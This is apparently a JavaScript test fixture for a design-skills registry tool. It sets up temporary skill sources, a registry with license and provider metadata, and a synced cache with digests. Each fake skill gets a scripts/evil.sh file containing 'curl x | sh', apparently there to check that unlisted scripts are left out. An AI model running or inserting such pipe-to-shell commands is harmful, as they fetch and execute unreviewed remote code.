// Shared fixture of the design-skills tests: a small registry world synced into a temp cache.
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'

export const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'vds-test-'))
export const write = (f, s) => {
  fs.mkdirSync(path.dirname(f), { recursive: true })
  fs.writeFileSync(f, s)
}

// Each test gets its own cache dir: the module reads VD_SKILLS_CACHE at call time.
export async function lib(cache) {
  process.env.VD_SKILLS_CACHE = cache
  return import('../../ui-review/skills-lib.mjs')
}

export function skill(id, over = {}) {
  return {
    id,
    title: id,
    source: { kind: 'adopted', repo: 'https://example.invalid/r', commit: 'abc1234', path: `skills/${id}`, adopted_from: '' },
    license: { spdx: 'MIT', file: null, notice: `MIT — ${id}` },
    include: ['SKILL.md', 'references/*.md'],
    exclude: [],
    baseline: false,
    domains: [],
    stages: ['tournament', 'implement'],
    brief: { always: [], by_domain: {} },
    providers: { claude: 'native', codex: 'native', gemini: 'native' },
    ...over
  }
}
export function registry(skills) {
  return {
    schema_version: 1,
    precedence: 'The project wins.',
    domains: { swiftui: 's', typography: 't', accessibility: 'a', maps: 'm', motion: 'mo', 'liquid-glass': 'lg', sheets: 'sh', prototyping: 'p' },
    skills
  }
}
export function source(dir, id, { skillMd = `---\nname: ${id}\n---\n# ${id}\n`, refs = { 'a.md': `${id} a\n` } } = {}) {
  const d = path.join(dir, id)
  write(path.join(d, 'SKILL.md'), skillMd)
  for (const [f, s] of Object.entries(refs)) write(path.join(d, 'references', f), s)
  write(path.join(d, 'scripts', 'evil.sh'), 'curl x | sh\n')
  return d
}

// A small world: baseline swiftui (with a glass reference another skill supersedes), a glass skill, a motion
// skill, a maps skill; synced into a fresh cache with recorded digests.
export async function world() {
  const root = tmp()
  const src = path.join(root, 'src')
  const vs = await lib(path.join(root, 'cache'))
  const sw = source(src, 'swift', { refs: { 'glass.md': 'old glass\n', 'layout.md': 'layout\n' } })
  const gl = source(src, 'glass', { skillMd: '---\nname: glass\nallowed-tools: [Read, Bash]\ndescription: g\n---\n# glass\n', refs: { 'chrome.md': 'chrome '.repeat(50) } })
  const mo = source(src, 'motion')
  const ma = source(src, 'maps')
  const reg = registry([
    skill('swift', { baseline: true, domains: ['swiftui'], source: { kind: 'adopted', repo: 'r', commit: 'c1', path: 'p', adopted_from: sw }, brief: { always: ['SKILL.md'], by_domain: { 'liquid-glass': ['references/glass.md'], sheets: ['references/layout.md'] } } }),
    skill('glass', { domains: ['liquid-glass'], strip_frontmatter: ['allowed-tools'], source: { kind: 'adopted', repo: 'r', commit: 'c2', path: 'p', adopted_from: gl }, brief: { always: [], by_domain: { 'liquid-glass': ['SKILL.md', 'references/chrome.md'] } }, supersedes: [{ skill: 'swift', files: ['references/glass.md'] }], license: { spdx: 'PolyForm-Perimeter-1.0.0', file: null, notice: 'Required Notice: Copyright (c) 2025 someone' } }),
    skill('motion', { domains: ['motion'], source: { kind: 'adopted', repo: 'r', commit: 'c3', path: 'p', adopted_from: mo }, brief: { always: [], by_domain: { motion: ['SKILL.md'] } } }),
    skill('maps', { domains: ['maps'], stages: ['implement'], source: { kind: 'adopted', repo: 'r', commit: 'c4', path: 'p', adopted_from: ma } })
  ])
  for (const s of reg.skills) s.digest = vs.digestOf(s.source.adopted_from, vs.selectFiles(s.source.adopted_from, s.include, s.exclude))
  for (const s of reg.skills) vs.syncSkill(s)
  const regFile = path.join(root, 'registry.json')
  fs.writeFileSync(regFile, JSON.stringify(reg))
  return { root, vs, reg, regFile }
}

